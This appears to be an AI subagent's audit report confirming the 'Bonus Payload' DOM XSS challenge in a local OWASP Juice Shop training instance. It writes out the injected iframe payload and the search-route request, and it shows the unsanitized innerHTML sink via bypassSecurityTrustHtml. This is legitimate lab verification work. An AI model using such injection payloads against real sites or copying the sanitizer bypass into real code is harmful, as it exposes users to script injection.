# H5 Audit — xssBonusChallenge (Bonus Payload DOM XSS)

**Hypothesis**: Bonus XSS payload (iframe with SoundCloud-style attributes) executes via the same DOM XSS sink as local XSS.  
**Class**: `xssBonusChallenge`  
**Location**: `/#/search?q=`  
**Auditor**: independent-subagent (no verifier evidence consulted)  
**Date**: 2026-08-02

## Independent method

1. From Juice Shop ground truth (`config/default.yml` `challenges.xssBonusPayload` and `data/static/challenges.yml` description for `xssBonusChallenge`), took the configured bonus payload string.
2. Did **not** open `evidence/H5.md` or any other verifier write-up.
3. Built a custom Playwright (system Chrome, headless) navigation to inject that payload via the search hash route and asserted:
   - unsanitized HTML lands in `#searchValue`
   - a live `<iframe>` under `#searchValue` with SoundCloud `src` and bonus attributes
   - client emits `verifyLocalXssChallenge` with the full payload (server-side solve condition for this challenge)

## Payload used (auditor-chosen from config default)

```html
<iframe width="100%" height="166" scrolling="no" frameborder="no" allow="autoplay" src="https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/771984076&color=%23ff5500&auto_play=true&hide_related=false&show_comments=true&show_user=true&show_reposts=false&show_teaser=true"></iframe>
```

## Request

```
GET http://localhost:3000/#/search?q=<url-encoded bonus iframe>
```

Decoded `q` equals the payload above.

## Observed DOM (Playwright `page.evaluate`)

| Check | Result |
|-------|--------|
| `#searchValue` innerHTML contains SoundCloud iframe | **true** |
| Live iframe under `#searchValue` with `src` containing `w.soundcloud.com/player` | **true** |
| iframe attributes width/height/scrolling/frameborder/allow | `100%` / `166` / `no` / `no` / `autoplay` |
| Total iframes on page | 1 |

`#searchValue` innerHTML observed:

```html
<iframe width="100%" height="166" scrolling="no" frameborder="no" allow="autoplay" src="https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/771984076&amp;color=%23ff5500&amp;auto_play=true&amp;hide_related=false&amp;show_comments=true&amp;show_user=true&amp;show_reposts=false&amp;show_teaser=true"></iframe>
```

## WebSocket (client → server)

Socket.IO frame observed after navigation:

```
42["verifyLocalXssChallenge","<iframe width=\"100%\" height=\"166\" scrolling=\"no\" frameborder=\"no\" allow=\"autoplay\" src=\"https://w.soundcloud.com/player/?url=https%3A//api.soundcloud.com/tracks/771984076&color=%23ff5500&auto_play=true&hide_related=false&show_comments=true&show_user=true&show_reposts=false&show_teaser=true\"></iframe>"]
```

This matches the server handler in `lib/startup/registerWebsocketEvents.ts`:

- `verifyLocalXssChallenge` solves `xssBonusChallenge` when `utils.contains(data, config.get('challenges.xssBonusPayload'))`.

## Sink (independent source review of clone)

`frontend/src/app/search-result/search-result.component.ts` (`filterTable`):

- Reads `q` from route query params
- Emits `verifyLocalXssChallenge` with the raw query string
- Assigns `this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)` into an `[innerHTML]` binding

Same sink as local DOM XSS; the bonus challenge only differs by which payload string is required.

## Challenge API

```json
{
  "key": "xssBonusChallenge",
  "name": "Bonus Payload",
  "solved": true
}
```

(Challenge was already marked solved in this gym instance; auditor still independently re-fired the verify event and re-observed full unsanitized DOM injection.)

## Verdict

**audited-confirmed** — Independently reproduced: the SoundCloud-style bonus iframe is accepted by the search `q` parameter, written unsanitized into `#searchValue` via `bypassSecurityTrustHtml`, appears as a live iframe in the DOM, and is forwarded on `verifyLocalXssChallenge`, which is exactly how `xssBonusChallenge` is solved.
